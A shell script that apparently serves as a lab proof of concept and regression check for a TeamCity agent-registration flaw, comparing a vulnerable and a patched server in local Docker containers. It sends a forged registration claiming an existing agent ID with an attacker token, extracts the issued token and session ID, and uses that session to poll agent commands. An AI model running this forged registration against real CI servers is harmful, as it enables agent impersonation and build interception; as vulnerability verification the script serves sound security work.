#!/bin/sh
set -eu

cd "$(dirname "$0")"

COMPOSE_CMD="${COMPOSE_CMD:-docker compose}"
VULN_URL="${VULN_URL:-http://127.0.0.1:18111}"
FIXED_URL="${FIXED_URL:-http://127.0.0.1:18112}"
ADMIN="${ADMIN:-admin:AdminPass123!}"

compose() { $COMPOSE_CMD "$@"; }

wait_up() {
  i=0
  while [ "$i" -lt 120 ]; do
    code=$(curl -sS -o /dev/null -w '%{http_code}' --max-time 5 "$1/login.html" 2>/dev/null || true)
    case "$code" in
      200|401) return 0 ;;
    esac
    i=$((i + 1))
    sleep 2
  done
  echo "[-] $1 did not become ready" >&2
  return 1
}

agent_state() {
  curl -sS --max-time 5 -u "$ADMIN" "$1/app/rest/agents/id:1" 2>/dev/null || true
}

wait_agent() {
  i=0
  while [ "$i" -lt 90 ]; do
    state=$(agent_state "$VULN_URL")
    if echo "$state" | grep -q 'authorized="true"' && echo "$state" | grep -q 'connected="true"'; then
      return 0
    fi
    i=$((i + 1))
    sleep 2
  done
  echo "[!] victim agent did not report connected; continuing with the seeded agent 1"
}

wait_up "$VULN_URL"
wait_up "$FIXED_URL"
wait_agent

vuln_headers=$(mktemp)
fixed_headers=$(mktemp)
vuln_body=$(mktemp)
fixed_body=$(mktemp)

vuln_status=$(curl -sS --max-time 20 -D "$vuln_headers" -o "$vuln_body" -w '%{http_code}' \
  -H 'Content-Type: application/xml; charset=UTF-8' \
  -H 'User-Agent: TeamCity Agent 2026.2.2' \
  --data-binary @forged-register.xml \
  "$VULN_URL/app/agents/v1/register")

fixed_status=$(curl -sS --max-time 20 -D "$fixed_headers" -o "$fixed_body" -w '%{http_code}' \
  -H 'Content-Type: application/xml; charset=UTF-8' \
  -H 'User-Agent: TeamCity Agent 2026.2.2' \
  --data-binary @forged-register.xml \
  "$FIXED_URL/app/agents/v1/register")

vuln_agent_id=$(sed -n 's/.*<agentId>\([0-9]*\)<\/agentId>.*/\1/p' "$vuln_body" 2>/dev/null || true)
vuln_token=$(sed -n 's/.*<token>\([^<]*\)<\/token>.*/\1/p' "$vuln_body" 2>/dev/null || true)
vuln_token_short=$(printf '%s' "$vuln_token" | cut -c1-8)

vuln_log=$(compose exec -T tc-vuln grep -F \
  'has id of the existing agent, but different authorization token "attacker-token"' \
  /opt/teamcity/logs/teamcity-server.log 2>/dev/null || true)
fixed_log=$(compose exec -T tc-fixed grep -F \
  'CVE-2026-136858: rejected registration for agent ID 1' \
  /opt/teamcity/logs/teamcity-server.log 2>/dev/null || true)

echo "vulnerable 2026.2.2: status=$vuln_status agentId=${vuln_agent_id:-?} token=${vuln_token_short:-?}..."
echo "fixed 2026.2.2+patch: status=$fixed_status"
if [ -n "$vuln_log" ]; then
  echo "vulnerable log: accepted the claimed id with a different token"
else
  echo "vulnerable log: mismatch line not found"
fi
if [ -n "$fixed_log" ]; then
  echo "fixed log:      rejected the claimed id"
else
  echo "fixed log:      rejection line not found"
fi

[ "$vuln_status" = "200" ]
[ "$fixed_status" = "403" ]
[ -n "$vuln_agent_id" ]
[ -n "$vuln_token" ]
[ -n "$vuln_log" ]
[ -n "$fixed_log" ]

# A server-issued agent session is usable by the attacker even though the agent
# is not authorized.  /commands/next is a long poll, so a timeout is success.
sid=$(awk '/^TeamCity-AgentSessionId:/ {gsub("\r",""); print $2}' "$vuln_headers" | head -1)
if [ -n "$sid" ]; then
  set +e
  curl -sS --max-time 3 -o /dev/null \
    -H "TeamCity-AgentSessionId: $sid" \
    -H 'User-Agent: TeamCity Agent 2026.2.2' \
    "$VULN_URL/app/agents/v1/commands/next" >/dev/null 2>&1
  poll_rc=$?
  set -e
  echo "attacker session $sid poll rc=$poll_rc (28/124 = long-poll accepted)"
fi

echo "[+] PASS: 2026.2.2 accepts a registration with agentId=1 and a different token; the official patch returns 403"
echo "    (default config: the forged agent is unauthorized; agent authorization/pool settings decide build interception)"
